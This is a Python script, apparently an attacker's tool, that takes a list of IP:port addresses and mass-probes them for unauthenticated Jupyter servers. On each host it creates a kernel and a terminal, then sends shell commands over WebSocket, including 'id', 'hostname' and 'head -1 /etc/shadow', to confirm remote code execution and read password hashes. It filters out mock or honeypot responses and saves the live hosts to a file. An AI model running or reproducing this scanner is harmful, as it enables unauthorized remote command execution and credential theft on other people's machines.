#!/usr/bin/env python3
"""Jupyter 面板严格验收：L1 结构自证 + L2 命令自证。

用法:
  python3 jupyter_strict_check.py -i candidates.txt [-o verified.txt] [-t 40]

输入: 每行 http(s)://ip:port
输出: 通过 L2（真终端能回显）的地址追加到 verified.txt，stdout 打印身份行

L1: POST /api/kernels -> GET /api/kernels/<id> == 200，且 /api/kernels 列表非空
L2: POST /api/terminals -> WS /terminals/websocket/<name> -> echo A$RANDOM 必须回数字
"""
import argparse, json, ssl, sys, time
from concurrent.futures import ThreadPoolExecutor

import requests
import websocket

requests.packages.urllib3.disable_warnings()
UA = {"User-Agent": "Mozilla/5.0"}
HEAD = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}


def l1_kernel(base, s):
    try:
        kr = s.post(base + "/api/kernels", json={}, headers=HEAD, timeout=8, verify=False)
        if kr.status_code not in (200, 201):
            return False, f"create_{kr.status_code}"
        kid = kr.json().get("id")
        g = s.get(base + "/api/kernels/" + kid, headers=UA, timeout=6, verify=False)
        lst = s.get(base + "/api/kernels", headers=UA, timeout=6, verify=False)
        ok = g.status_code == 200 and lst.text.strip() not in ("[]", "")
        return ok, "kernel_ok" if ok else "kernel_not_persisted"
    except Exception as e:
        return False, "L1_" + str(e)[:60]


def l2_terminal(base, s):
    try:
        r = s.post(base + "/api/terminals", json={}, headers=HEAD, timeout=8, verify=False)
        if r.status_code not in (200, 201):
            return None, f"term_{r.status_code}"
        name = r.json().get("name")
        wsur = base.replace("https://", "wss://").replace("http://", "ws://") + \
               f"/terminals/websocket/{name}"
        ws = websocket.create_connection(wsur, timeout=10,
                                         sslopt={"cert_reqs": ssl.CERT_NONE},
                                         header=["User-Agent: Mozilla/5.0"], suppress_origin=True)
        ws.send(json.dumps(["stdin", "echo R$RANDOM; id; hostname; head -1 /etc/shadow 2>/dev/null\r"]))
        out, t0 = [], time.time()
        while time.time() - t0 < 8:
            try:
                m = json.loads(ws.recv())
                if m[0] == "stdout":
                    out.append(m[1])
            except Exception:
                break
        ws.close()
        try:
            s.delete(base + f"/api/terminals/{name}", headers=UA, timeout=5, verify=False)
        except Exception:
            pass
        txt = "".join(out)
        # 真机: R 后面有数字；mock: 只有 "R"
        real = any(ch.isdigit() for ch in txt.split("R")[-1][:8]) if "R" in txt else False
        return (txt.strip()[-200:] if real else None), ("live" if real else "canned")
    except Exception as e:
        return None, "L2_" + str(e)[:60]


def check(base):
    s = requests.Session()
    ok, why = l1_kernel(base, s)
    if not ok:
        return base, "L1_FAIL", why, ""
    ident, why2 = l2_terminal(base, s)
    if not ident:
        return base, "L2_FAIL", why2, ""
    return base, "VERIFIED", "live", ident


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-i", "--input", required=True)
    ap.add_argument("-o", "--output", default="verified.txt")
    ap.add_argument("-t", "--threads", type=int, default=30)
    a = ap.parse_args()
    tg = [l.strip() for l in open(a.input) if l.strip()]
    print(f"[*] {len(tg)} candidates")
    with ThreadPoolExecutor(a.threads) as ex, open(a.output, "a") as f:
        for base, verdict, why, ident in ex.map(check, tg):
            if verdict == "VERIFIED":
                f.write(base + "\n"); f.flush()
                print(f"[REAL] {base} :: {ident[:120]}")
            else:
                print(f"[drop] {base} {why}")


if __name__ == "__main__":
    main()
